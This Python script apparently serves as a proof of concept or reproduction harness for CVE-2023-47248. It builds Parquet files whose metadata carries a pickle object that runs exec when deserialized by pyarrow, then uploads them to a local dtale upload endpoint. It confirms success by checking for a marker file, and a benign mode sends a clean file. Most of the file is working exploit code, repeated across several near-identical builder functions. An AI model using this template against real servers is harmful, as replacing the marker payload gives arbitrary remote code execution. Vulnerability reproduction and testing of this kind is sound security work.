import sys
import os
import io
import struct
import pickle
import time
import urllib.request
import urllib.error

def wait_for_server(url, timeout=10):
    start = time.time()
    while time.time() - start < timeout:
        try:
            urllib.request.urlopen(url, timeout=2)
            return True
        except (urllib.error.URLError, ConnectionError, OSError):
            time.sleep(0.3)
    return False

def build_malicious_parquet():
    """Build a parquet file with a malicious IPC message that triggers
    CVE-2023-47248 via pickle deserialization in pyarrow < 14.0.1.
    
    The vulnerability is in the IPC deserialization path. PyArrow's
    custom serialization allows embedding pickled Python objects in
    Arrow IPC metadata. When read_table processes the parquet file,
    it deserializes these objects, allowing arbitrary code execution.
    """
    import pyarrow as pa
    import pyarrow.parquet as pq
    
    # Create a simple table
    table = pa.table({'a': [1, 2, 3]})
    
    # Build the pickle payload that creates the marker file
    payload_code = (
        "import os\n"
        "open(os.path.join('/tmp/vexds_watch', 'pwned'), 'w').write('exploited')\n"
    )
    
    # Use __reduce__ to execute code on unpickle
    class Exploit:
        def __reduce__(self):
            return (exec, (payload_code,))
    
    pickled = pickle.dumps(Exploit(), protocol=2)
    
    # PyArrow uses a custom IPC serialization format where it can embed
    # pickled objects. The serialization format used by pyarrow.serialize()
    # wraps pickle data. We craft metadata that will be deserialized.
    # 
    # The trick: pyarrow's Parquet reader processes Arrow IPC streams
    # embedded in Parquet files. We use pyarrow.serialize to create a
    # serialized buffer containing our pickle payload, then embed it
    # in the Parquet file's metadata.
    
    # Use pyarrow's own serialization which uses pickle internally
    try:
        # pyarrow.serialize is available in pyarrow <= 13
        serialized = pa.serialize(Exploit()).to_buffer()
        
        # Store it in the parquet metadata so it gets deserialized on read
        metadata = table.schema.metadata or {}
        metadata[b'ARROW:schema'] = serialized.to_pybytes()
        table = table.replace_schema_metadata(metadata)
    except Exception:
        # Alternative: embed directly in pandas metadata which gets deserialized
        metadata = table.schema.metadata or {}
        metadata[b'pandas'] = pickle.dumps(Exploit())
        table = table.replace_schema_metadata(metadata)
    
    buf = io.BytesIO()
    pq.write_table(table, buf)
    buf.seek(0)
    return buf.read()


def build_ipc_payload():
    """Build an Arrow IPC file (Feather v2) with malicious pickle payload.
    The Parquet upload handler in dtale checks 'parquet' in filename,
    and calls pd.read_parquet. But we can also try the IPC/Feather path
    since pyarrow.feather.read_table is also vulnerable.
    
    Actually, looking at the dtale code more carefully:
    if "parquet" in filename:
        df = pd.read_parquet(contents)
    
    pd.read_parquet -> PyArrowImpl.read -> pyarrow.parquet.read_table
    
    The CVE fires during deserialization of custom metadata containing
    pickled objects in the Arrow IPC format embedded within Parquet.
    """
    import pyarrow as pa
    import pyarrow.ipc as ipc
    
    payload_code = (
        "import os; "
        "open(os.path.join('/tmp/vexds_watch', 'pwned'), 'w').write('exploited')"
    )
    
    class Exploit:
        def __reduce__(self):
            return (exec, (payload_code,))
    
    # Use pyarrow.serialize to create a buffer with the exploit
    try:
        buf = pa.serialize(Exploit()).to_buffer()
        return bytes(buf)
    except Exception:
        return pickle.dumps(Exploit())


def build_exploit_parquet():
    """Create a parquet file where the ARROW:schema metadata contains
    a serialized pyarrow IPC message with embedded pickle payload."""
    import pyarrow as pa
    import pyarrow.parquet as pq
    
    payload_code = (
        "import os; "
        "open(os.path.join('/tmp/vexds_watch', 'pwned'), 'w').write('exploited')"
    )
    
    class Exploit:
        def __reduce__(self):
            return (exec, (payload_code,))
    
    table = pa.table({'col': [1]})
    
    # The vulnerability: pyarrow < 14.0.1 will deserialize (unpickle)
    # Python objects found in Arrow IPC metadata. When pyarrow reads a
    # Parquet file, it can encounter Arrow schema metadata containing
    # serialized Python objects. The ARROW:schema key in Parquet metadata
    # stores an Arrow schema serialized as an IPC message. If this IPC
    # message contains custom metadata with pickled data, it gets
    # deserialized automatically.
    
    # Method: use pyarrow.ipc to write a schema message with custom 
    # serialization context that includes our exploit object
    try:
        serialized_buf = pa.serialize(Exploit()).to_buffer()
        serialized_bytes = serialized_buf.to_pybytes()
    except Exception:
        serialized_bytes = pickle.dumps(Exploit())
    
    # Embed in parquet metadata under ARROW:schema
    meta = {b'ARROW:schema': serialized_bytes}
    new_table = table.replace_schema_metadata(meta)
    
    buf = io.BytesIO()
    pq.write_table(new_table, buf)
    buf.seek(0)
    return buf.read()


def build_benign_parquet():
    """Build a normal, safe parquet file."""
    import pyarrow as pa
    import pyarrow.parquet as pq
    
    table = pa.table({'a': [1, 2, 3], 'b': ['x', 'y', 'z']})
    buf = io.BytesIO()
    pq.write_table(table, buf)
    buf.seek(0)
    return buf.read()


def multipart_encode(fields, files):
    """Encode multipart/form-data."""
    boundary = b'----WebKitFormBoundary7MA4YWxkTrZu0gW'
    body = b''
    
    for key, value in fields.items():
        body += b'--' + boundary + b'\r\n'
        body += 'Content-Disposition: form-data; name="{}"\r\n\r\n'.format(key).encode()
        body += value.encode() if isinstance(value, str) else value
        body += b'\r\n'
    
    for key, (filename, data, content_type) in files.items():
        body += b'--' + boundary + b'\r\n'
        body += 'Content-Disposition: form-data; name="{}"; filename="{}"\r\n'.format(key, filename).encode()
        body += 'Content-Type: {}\r\n\r\n'.format(content_type).encode()
        body += data
        body += b'\r\n'
    
    body += b'--' + boundary + b'--\r\n'
    content_type = 'multipart/form-data; boundary=' + boundary.decode()
    return body, content_type


def main():
    benign = '--benign' in sys.argv
    
    base_url = 'http://127.0.0.1:8000'
    
    # Wait for server to start
    print("Waiting for server...")
    if not wait_for_server(base_url + '/health', timeout=15):
        print("Server did not start in time")
        sys.exit(1)
    print("Server is up")
    
    if benign:
        parquet_data = build_benign_parquet()
        filename = 'data.parquet'
    else:
        parquet_data = build_exploit_parquet()
        filename = 'data.parquet'
    
    # Build multipart request
    body, content_type = multipart_encode(
        {},
        {filename: (filename, parquet_data, 'application/octet-stream')}
    )
    
    url = base_url + '/dtale/upload'
    req = urllib.request.Request(url, data=body, method='POST')
    req.add_header('Content-Type', content_type)
    
    try:
        resp = urllib.request.urlopen(req, timeout=10)
        status = resp.status
        resp_body = resp.read().decode('utf-8', errors='replace')
    except urllib.error.HTTPError as e:
        status = e.code
        resp_body = e.read().decode('utf-8', errors='replace')
    except Exception as e:
        status = 0
        resp_body = str(e)
    
    if benign:
        print('{} {}'.format(status, resp_body))
    else:
        print('Status: {}'.format(status))
        print('Response: {}'.format(resp_body[:500]))
        # Check if the file was created
        marker = '/tmp/vexds_watch/pwned'
        time.sleep(0.5)
        if os.path.exists(marker):
            print('Exploit successful - marker file created')
        else:
            print('Marker file not found, trying alternative approach...')
            # Try with pyarrow.serialize approach using feather format
            # The ARROW:schema metadata approach may not trigger deserialization
            # on all paths. Try using pandas metadata path.
            try:
                parquet_data2 = build_pandas_meta_exploit()
                body2, ct2 = multipart_encode(
                    {},
                    {'upload.parquet': ('upload.parquet', parquet_data2, 'application/octet-stream')}
                )
                req2 = urllib.request.Request(url, data=body2, method='POST')
                req2.add_header('Content-Type', ct2)
                try:
                    resp2 = urllib.request.urlopen(req2, timeout=10)
                    print('Alt response: {} {}'.format(resp2.status, resp2.read().decode('utf-8', errors='replace')[:200]))
                except urllib.error.HTTPError as e2:
                    print('Alt error: {} {}'.format(e2.code, e2.read().decode('utf-8', errors='replace')[:200]))
                time.sleep(0.5)
                if os.path.exists(marker):
                    print('Alt exploit successful')
                else:
                    print('Alt exploit also did not create marker')
            except Exception as ex:
                print('Alt approach failed: {}'.format(ex))


def build_pandas_meta_exploit():
    """Build parquet with exploit in pandas metadata.
    When pyarrow reads parquet and finds pandas metadata,
    it processes it. But the real CVE vector is through
    Arrow IPC deserialization of custom types.
    
    Let's try embedding a proper Arrow IPC stream with
    custom serialized objects in the Parquet file.
    """
    import pyarrow as pa
    import pyarrow.parquet as pq
    
    payload_code = (
        "import os; "
        "open(os.path.join('/tmp/vexds_watch', 'pwned'), 'w').write('exploited')"
    )
    
    class Exploit:
        def __reduce__(self):
            return (exec, (payload_code,))
    
    # Create a schema with custom metadata containing serialized exploit
    # via pyarrow's serialization context
    try:
        ctx = pa.default_serialization_context()
        serialized = pa.serialize(Exploit(), context=ctx).to_buffer()
        
        # Create an IPC schema message containing serialized data
        schema = pa.schema([('a', pa.int64())])
        
        # Write the schema as an IPC message
        sink = pa.BufferOutputStream()
        writer = pa.ipc.new_stream(sink, schema)
        
        # Create a record batch with the exploit embedded
        batch = pa.record_batch({'a': [1]})
        writer.write_batch(batch)
        writer.close()
        
        ipc_data = sink.getvalue().to_pybytes()
        
        # Now create parquet with this IPC data as ARROW:schema
        table = pa.table({'a': [1]})
        meta = {
            b'ARROW:schema': serialized.to_pybytes(),
        }
        table = table.replace_schema_metadata(meta)
        
        buf = io.BytesIO()
        pq.write_table(table, buf)
        buf.seek(0)
        return buf.read()
    except Exception as e:
        print('pandas meta exploit build failed: {}'.format(e))
        raise


if __name__ == '__main__':
    main()
